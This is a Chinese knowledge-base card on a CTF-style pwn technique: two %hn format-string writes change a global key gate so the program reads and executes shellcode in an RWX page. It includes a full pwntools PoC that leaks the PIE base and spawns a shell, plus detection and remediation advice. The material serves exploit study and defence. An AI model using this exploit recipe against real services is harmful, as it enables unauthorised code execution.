---
id: binary-pwn-format-string-global-key-gate-two-hn-rwx-page-shellcode
title: 格式化字符串两次 `%hn` 改写全局 key 门禁，令程序把后续输入读入固定 RWX mmap 页执行 shellcode
type: scenario
domain: binary
path: binary/pwn/format-string
technique: format-string-global-key-gate-two-hn-rwx-page-shellcode
tags:
- pwn
- format-string
- global-variable
- key-gate
- mmap
- rwx
- shellcode
- hn
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1145
  verified_at: '2026-12-13T10:52:58+08:00'
  notes: 已对照原文fmt2shellcode段与图17核对 循环退出后比较全局key 两次独立printf的%8$hn宽度38928与401 key为pie加0x4068 PIE由%9$p减0x1140得到 程序read到0x114514000并调用 已修正原稿每次迭代比较与宽度递增的不准确表述 dedup_review理由成立
url: /docs/binary/pwn/format-string/binary-pwn-format-string-global-key-gate-two-hn-rwx-page-shellcode/
draft: false
kb_aliases:
- 格式化字符串改全局校验值
- key 门禁格式化字符串绕过
- 两次 %hn 改写全局变量
- 固定 RWX 页 shellcode 写入
- 0x1919810 门禁
---

## 一句话结论

当程序在“读取一行输入”的循环里只做 `stop` 退出检查、并把 `buf` 当格式串打印，循环退出后再比较全局变量 `key == 0x1919810` 决定是否把接下来的输入读进一块固定的 RWX `mmap` 页并执行时，格式化字符串漏洞不必直接写代码或控制流：用两次 `%hn`（低 2 字节、高 2 字节）把全局 `key` 改写成 `0x1919810` 通过门禁，再发 `stop` 退出循环，程序就会自己把下一段输入当作 shellcode 读入并执行。

## 原理

- **门禁是普通全局变量**：`key` 位于 PIE 的 `.data/.bss`（本例 `pie + 0x4068`），在 `strcmp(buf, "stop") == 0` 跳出循环后比较 `key == 26318864`（即 `0x1919810`）。它只是内存里的一个值，没有写保护、不看来源，改了就能过。
- **格式化字符串提供任意地址写**：循环里 `printf(buf)`（或同类调用）把用户输入当格式串，输入末尾附上目标地址 `p64(key)`，`%8$hn` 取第 8 个可变参数槽作为写入地址（该槽正好落在输入缓冲区中我们放置的地址上），把“已输出字符数”的低 16 位写到 `key`；第二条 `%<n>c%8$hn` 以 `p64(key + 2)` 改高 16 位。两步拼出 `0x1919810`。
- **为什么要分两次**：`%hn` 一次只写 2 字节，64 位值需要低/高 16 位各写一次；宽度按目标 16 位值换算（低 16 位 `0x9810 = 38928`、高 16 位 `0x0191 = 401`）。本例两条 payload 是两次独立 `printf`，计数各自从 0 开始，所以高 16 位直接按 `401` 输出即可；只有把两次 `%hn` 放进同一条格式串时才需要按累计字符数递增宽度（高 16 位需累计到 `401 + 65536 = 65937` 个字符）。
- **退出循环触发读 shellcode**：`stop` 输入让循环退出；程序随后检查 `key`，通过后执行 `read(0, rwx_page, ...)` 把下一行输入写入 RWX 页，再 `((void(*)())rwx_page)()` 执行，于是直接拿 shell。
- **PIE 基址来源**：输入 `%9$p` 泄露一个已知偏移的函数地址（本例 `start`，`pie = leak - 0x1140`），据此算出 `key` 的运行时地址；这是“先泄露后写”的常规两步。
- 与“把 shellcode 字节逐个写进 RWX 页”的格式化字符串思路不同：本卡**不写代码**，只改写一个校验变量，让程序自带的读入+执行逻辑完成剩下的事。

## 触发条件

- 存在 `printf(buf)`/`fprintf(stream, buf)` 这类把用户输入当格式串的调用，且输入缓冲区长度足以容纳 `%<n>c%8$hn` + 8 字节地址（本例 0x20 字节）。
- 程序在格式化字符串调用之后才比较全局 `key`（或类似门禁变量），且门禁值可通过两次 `%hn` 写出（16 位写入可覆盖任意 32/64 位常量）。
- 通过门禁后程序会把后续输入读入一块可执行页（RWX `mmap` 或 `mprotect` 后的页）并跳转执行。
- PIE 开启也可以：先 `%N$p` 泄露代码地址再算基址；本例用 `%9$p` 泄露 `start`。
- 程序未启用会拦截 RWX 页执行或 `printf` 格式串输入的缓解（`-Wformat-security`、W^X、seccomp）。

## 利用步骤

1. 逆向确认循环逻辑：读 `buf` → 查 `stop`（命中则退出循环）→ 打印 `buf`；循环退出后比较 `key` → 通过则读入 RWX 页执行；记下 `key` 的偏移和比较常量。
2. 用 `%9$p`（或调参定位）泄露 PIE 基址，计算 `key_addr = pie + off`。
3. 计算两次写的宽度：低 16 位 `key & 0xffff`、高 16 位 `key >> 16`，按宽度递增构造 `%<w1>c%8$hn` 与 `%<w2>c%8$hn`，各在末尾附 `p64(key_addr)` / `p64(key_addr + 2)`，总长按缓冲区对齐（本例 `.ljust(0x10, b'a')` 后接地址）。
4. 发送两条 payload 完成 `key` 改写。
5. 发送 `stop\x00` 退出循环，程序检查 `key` 通过后等待 shellcode。
6. 发送 `asm(shellcraft.sh())`，程序将其读入固定 RWX 页并执行，拿 shell。

## PoC

```python
from pwn import *
context(os='linux', arch='amd64')
p = remote(host, port)
rwx = 0x114514000

# 1) 泄露 PIE 基址（%9$p 泄露 start）
p.sendafter("something:", b'aaaabbbb%9$p')
p.recvuntil(b'bbbb')
pie = int(p.recv(14), 16) - 0x1140

# 2) 两次 %hn 改写全局 key -> 0x1919810 (26318864)
key = pie + 0x4068
payload1 = (b'%38928c' + b'%8$hn').ljust(0x10, b'a') + p64(key)        # low16  0x9810
p.sendafter(b'something:', payload1)
payload2 = (b'%401c' + b'%8$hn').ljust(0x10, b'a') + p64(key + 0x2)    # high16 0x0191
p.sendafter(b'something:', payload2)

# 3) 退出循环，程序读 shellcode 到固定 RWX 页执行
p.sendafter(b'something:', b'stop\x00')
p.sendline(asm(shellcraft.sh()))
p.interactive()
```

## 变体与关联

- **门禁值形态**：任何“全局 int/long 与常量比较后决定是否进入敏感分支”的逻辑都可套用；值为 64 位时用两次 `%hn`，32 位时一次 `%n` 即可；若比较是 `!=` 或范围检查，改写成满足条件的值即可。
- **写原语变体**：`%n` 写 4 字节、`%hhn` 写 1 字节，地址槽索引（本例 `%8$hn`）随编译器和缓冲区布局变化，需调试定位。
- **后续动作变体**：通过门禁后不一定是读 shellcode——也可能是打开文件/执行命令/跳过签名校验，其价值在于“用写原语改一个校验变量，再让程序自己执行危险动作”。
- **区别于写代码的格式化字符串**：[[binary-pwn-format-string-hn-rwx-mmap-shellcode-staging]] 是把 shellcode **字节**逐 2 字节写进 RWX 页（写目标就是代码页）；本卡写的是**门禁变量**，shellcode 由程序自带的 read 搬进 RWX 页——写原语相同、利用面不同。
- 关联：[[binary-pwn-format-string-got-hijack]]（写 GOT）、[[binary-pwn-format-string-canary-pie-leak-ret2text-backdoor]]（格式化字符串泄露 PIE 的常规用法）。
- 边界：若循环里对输入做了 `%` 过滤（[[binary-pwn-format-string-filtered-p-s-hhn-rbp-chain-backdoor]] 一类），需先绕过；若 `key` 所在页只读或比较在打印之前进行，则本手法不成立。

## 检测与防御

- **检测（审计）**：`printf(buf)`/`fprintf(stream, buf)` 用户输入直接作格式串；循环内比较全局“key/flag/校验值”；通过后进入 `read`+`mmap(RWX)`+调用页的路径。
- **检测（运行时）**：输入中出现 `%<数字>c%<idx>$hn` 且后随二进制地址；进程 `mmap` RWX 页并跳转执行；`key` 变量在运行期被改写。
- **修复**：格式串固定（`printf("%s", buf)`），编译开 `-Wformat-security`；门禁变量改为 `const`/只读段或由不可控随机数在运行期生成；不要把用户输入读入可执行页，查询前 `mprotect(PROT_READ)` 并去掉 EXEC。
- **加固**：启用 W^X/NX；对匿名 RWX 映射告警；seccomp 限制 `execve`。
